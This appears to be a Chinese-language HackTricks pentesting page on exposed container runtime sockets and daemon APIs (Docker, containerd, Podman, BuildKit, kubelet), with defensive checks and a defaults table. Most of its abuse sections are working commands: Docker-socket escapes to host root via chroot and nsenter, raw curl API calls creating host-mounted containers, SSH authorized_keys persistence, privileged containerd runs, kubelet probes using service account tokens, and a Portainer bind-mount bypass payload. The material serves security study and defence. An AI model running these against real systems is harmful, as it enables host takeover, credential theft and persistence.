# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>运行时 API 与守护进程暴露

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>概述

许多真实的容器失陷事件，根本不是从逃逸命名空间开始的。它们始于对运行时控制平面的访问。如果工作负载能够通过挂载的 Unix 套接字或暴露的 TCP 监听器与 `dockerd`、`containerd`、CRI-O、Podman 或 kubelet 通信， 攻击者可能就能够请求创建权限更高的新容器、挂载主机文件系统、加入主机命名空间，或获取敏感的节点信息。在这些情况下，运行时 API 才是真正的安全边界，而攻陷它在实际效果上几乎等同于攻陷主机。

因此，运行时套接字暴露应与内核防护分开记录。即使容器采用了常规的 seccomp、能力限制和 MAC 隔离，只要在容器内挂载了 `/var/run/docker.sock` 或 `/run/containerd/containerd.sock`，攻击者仍可能只需调用一次 API 就能攻陷主机。当前容器的内核隔离可能完全按设计正常运行，但运行时管理平面仍可能完全暴露。

## <span class="translation-source-anchor" id="daemon-access-models"></span>守护进程访问模型

Docker Engine 传统上通过本地 Unix 套接字 `unix:///var/run/docker.sock` 暴露其特权 API。历史上，它也曾通过 `tcp://0.0.0.0:2375` 之类的 TCP 监听器，或通过受 TLS 保护的 `2376` 端口监听器远程暴露。如果没有强 TLS 和客户端身份验证就远程暴露守护进程，实际上就等于把 Docker API 变成了远程 root 接口。

containerd、CRI-O、Podman 和 kubelet 也暴露了类似的高影响面。名称和工作流程虽有不同，但原理并无二致。如果某个接口允许调用方创建工作负载、挂载主机路径、获取凭据或修改正在运行的容器，那么它就是一个特权管理通道，应当按此对待。

容器管理 Web UI 也可能暴露同一安全边界，即使它没有向本地账户提供直接的套接字访问权限。例如，[Portainer issue #493](https://github.com/portainer/portainer/issues/493) 记录了一个旧版 1.11.1 构建中无需身份验证即可重置管理员密码的问题。只将本地可访问的 UI 视为审查线索：确认已安装的构建版本及其身份验证行为、实际管理员控制权限，以及其管理的端点是否能够创建带有可写主机绑定挂载的容器。[Portainer 文档](https://docs.portainer.io/admin/environments/add/docker/socket)指出，基于套接字的管理需要访问 Docker 套接字；无 root 模式或受限端点会改变对主机的影响。不要仅凭进程名称、端口或版本字符串，就推断存在身份验证缺陷或可获取主机 root 权限。

值得检查的常见本地路径包括：

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

较旧或更专用的技术栈也可能暴露 `dockershim.sock`、`frakti.sock` 或 `rktlet.sock` 等端点。这些端点在现代环境中并不常见，但遇到时也应同样谨慎对待，因为它们代表的是运行时控制面，而非普通应用套接字。

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>在管理代理上验证等效的 Docker API 挂载形式

管理界面可能允许创建容器，同时禁止绑定挂载主机目录。`HostConfig.Binds` 字符串和 `HostConfig.Mounts` 对象都可以通过 Docker API 请求绑定挂载。Portainer 的容器创建代理会检查 `Binds`，但会漏掉 `Mounts` 中 `Type: "bind"` 的条目。拥有容器创建权限的已认证非管理员用户，可以绕过绑定挂载限制，改用这个备用字段。<sup>[[3]](#references)[[4]](#references)</sup>相关请求正文片段如下：<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

如果受影响的代理接受了请求，守护进程就会以自身权限挂载源路径；读写挂载可能使容器访问主机文件。这是代理的授权漏洞，并非未经身份验证即可访问 Docker 守护进程。评估代理的绑定挂载限制时，应同时测试这两种 API 格式。<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>安全的远程访问

如果必须通过本地套接字以外的方式公开守护进程连接，则应使用 TLS 保护连接，并最好启用双向身份验证，以便守护进程验证客户端，客户端也验证守护进程。为了方便而通过明文 HTTP 开放 Docker 守护进程，是容器管理中最危险的旧习惯之一，因为其 API 功能强大，足以直接创建特权容器。

历史上常见的 Docker 配置模式如下：

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

在基于 systemd 的主机上，守护进程通信也可能显示为 `fd://`，这意味着进程会继承 systemd 预先打开的套接字，而不是自行直接绑定套接字。重要的教训不在于具体语法，而在于其安全后果。一旦守护进程开始监听权限控制严格的本地套接字以外的接口，传输安全和客户端身份验证就成了必需措施，而非可选的加固手段。

## <span class="translation-source-anchor" id="abuse"></span>滥用

如果存在运行时套接字，请确认它的类型、是否有兼容的客户端，以及是否能通过原始 HTTP 或 gRPC 访问：

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

这些命令很有用，因为它们可以区分路径失效、套接字已挂载但无法访问，以及特权 API 正在运行这几种情况。如果客户端调用成功，接下来就要确认 API 是否能启动一个带有主机绑定挂载或共享主机命名空间的新容器。

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>未安装客户端时

没有 `docker`、`podman` 或其他易用的命令行工具，并不意味着套接字是安全的。Docker Engine 通过 Unix 套接字使用 HTTP 通信，而 Podman 可通过 `podman system service` 提供兼容 Docker 的 API 和原生 Libpod API。这意味着，即使是只装有 `curl` 的精简环境，也可能足以操作守护进程：

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

对于受 `open_basedir` 限制的 PHP 代码执行，只要 PHP 进程拥有连接所需的操作系统权限，[Unix 套接字连接仍然是一条独立途径](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir)。

这在后利用阶段很重要，因为防御人员有时会移除常见的客户端二进制文件，却仍保留已挂载的管理套接字。在 Podman 主机上，请记住，rootful 和 rootless 部署中的高价值路径并不相同：rootful 服务实例使用 `unix:///run/podman/podman.sock`，rootless 实例则使用 `unix://$XDG_RUNTIME_DIR/podman/podman.sock`。

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>完整示例：通过 Docker 套接字获取主机 root 权限

如果可以访问 `docker.sock`，经典的逃逸方式是启动一个挂载主机根文件系统的新容器，然后在其中执行 `chroot`：

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

这样就能通过 Docker 守护进程直接以主机 root 权限执行操作。影响不局限于读取文件。进入新容器后，攻击者可以修改主机文件、窃取凭据、植入持久化机制，或启动其他特权工作负载。

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>完整示例：通过 Docker 套接字访问主机命名空间

如果攻击者更倾向于进入命名空间，而不是只访问文件系统：

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

这种方式通过请求运行时创建一个显式暴露主机命名空间的新容器来访问主机，而不是利用当前容器。

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Docker 套接字持久化模式

运行时控制也可用于实现持久化，而不仅仅是启动一次性 shell。通用模式是创建一个挂载主机目录的辅助容器，将授权访问材料或启动钩子写入所挂载的主机文件系统，然后验证主机是否会使用它。

示例形式：

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

根据操作人员想要证明的内容，同样的思路也可以用于 systemd 单元、cron 片段、应用程序启动文件或 SSH 密钥。关键在于，持久化更改是通过运行时守护进程对主机级文件系统的控制权限实现的，而不是通过提升原始容器内的权限。

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>通过原始 Docker API 进行辅助容器跳转

如果没有 Docker CLI，可以通过 Unix 套接字上的 HTTP 来驱动同样的主机挂载辅助容器流程。通用流程是：确认 API 可用，创建一个带有主机绑定挂载的辅助容器，启动它，创建一个 exec 实例，然后启动该 exec。

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

最后一个 `/exec/<id>/start` 请求取决于返回的 exec ID，但安全问题与具体的 JSON 细节无关：能够访问 rootful Docker 守护进程的原始 API，就足以请求启动权限更高的辅助工作负载。

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>完整示例：containerd 套接字

挂载的 `containerd` 套接字通常同样危险：<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

如果有更类似 Docker 的客户端，`nerdctl` 可能比 `ctr` 更方便，因为它提供了熟悉的标志，例如 `--privileged`、`--pid=host` 和 `-v`：

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

影响仍然是主机遭到入侵。即使没有 Docker 专用工具，其他运行时 API 仍可能提供同等的管理权限。在 Kubernetes 节点上，`crictl` 也可能足以进行侦察并与容器交互，因为它直接与 CRI 端点通信。

### <span class="translation-source-anchor" id="buildkit-socket"></span>BuildKit 套接字

`buildkitd` 容易被忽视，因为人们常把它看作“只是构建后端”，但这个守护进程仍然是一个特权控制平面。如果可以访问 `buildkitd.sock`，攻击者就可能运行任意构建步骤、检查工作节点的能力、使用来自已失陷环境的本地上下文， 并在守护进程配置为允许时，请求 `network.host` 或 `security.insecure` 等危险权限。

可先进行以下交互：

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

如果守护进程接受构建请求，请测试是否可使用不安全权限：

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

具体影响取决于守护进程的配置，但启用了宽松权限的 rootful BuildKit 服务绝非无害的开发便利工具。应将其视为另一个高价值的管理入口，尤其是在 CI 运行器和共享构建节点上。

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>通过 TCP 访问 Kubelet API

kubelet 并不是容器运行时，但它仍属于节点管理平面，通常也会纳入同一信任边界的讨论。如果工作负载可以访问 kubelet 安全端口 `10250`，或者节点凭据、kubeconfig 或代理权限遭到暴露，攻击者就可能枚举 Pod、获取日志， 或者在节点本地的容器中执行命令，而完全无需经过 Kubernetes API 服务器的准入流程。

先进行一些简单的探测：

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

如果 kubelet 或 API 服务器代理路径允许执行 `exec`，支持 WebSocket 的客户端就能借此在节点上的其他容器中执行代码。这也解释了为什么仅具有 `nodes/proxy` 的 `get` 权限比听起来更危险：请求仍可访问能够执行命令的 kubelet 端点，而这类直接与 kubelet 的交互不会出现在常规 Kubernetes 审计日志中。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>检查

这些检查旨在确认容器能否访问本应处于信任边界之外的任何管理平面。

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

这里值得关注的是：

- 挂载运行时套接字通常相当于直接获得管理权限，而不仅仅是泄露信息。
- 对于没有 TLS 的 `2375` TCP 监听端口，应视为存在远程攻陷风险。
- `DOCKER_HOST` 等环境变量通常表明，该工作负载是专门设计来与主机运行时通信的。

## <span class="translation-source-anchor" id="runtime-defaults"></span>运行时默认设置

| 运行时 / 平台 | 默认状态 | 默认行为 | 常见的手动弱化方式 |
| --- | --- | --- | --- |
| Docker Engine | 默认使用本地 Unix 套接字 | `dockerd` 监听本地套接字，且该守护进程通常以 root 权限运行 | 挂载 `/var/run/docker.sock`、暴露 `tcp://...:2375`，或 `2376` 上的 TLS 配置薄弱或缺失 |
| Podman | 默认使用无守护进程的 CLI | 普通本地使用无需长期运行的特权守护进程；启用 `podman system service` 后仍可能会开放 API 套接字 | 开放 `podman.sock`、广泛运行该服务、以 root 权限使用 API |
| containerd | 本地特权套接字 | 通过本地套接字暴露的管理 API，通常由更高层级的工具调用 | 挂载 `containerd.sock`、广泛开放 `ctr` 或 `nerdctl` 访问权限、暴露特权命名空间 |
| CRI-O | 本地特权套接字 | CRI 端点面向节点本地的受信任组件 | 挂载 `crio.sock`、向不受信任的工作负载暴露 CRI 端点 |
| Kubernetes kubelet | 节点本地管理 API | 不应允许 Pod 广泛访问 kubelet；根据身份验证和授权配置，访问可能会暴露 Pod 状态、凭据和执行功能 | 挂载 kubelet 套接字或证书、kubelet 身份验证薄弱、同时启用主机网络并可访问 kubelet 端点 |



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [containerd 套接字利用，第 1 部分](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Kubernetes API Server 绕过风险](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Portainer 安全公告 - 通过 HostConfig.Mounts 绕过绑定挂载限制](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - 虚拟化安全：ESXi 和 Proxmox 勒索软件案例](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
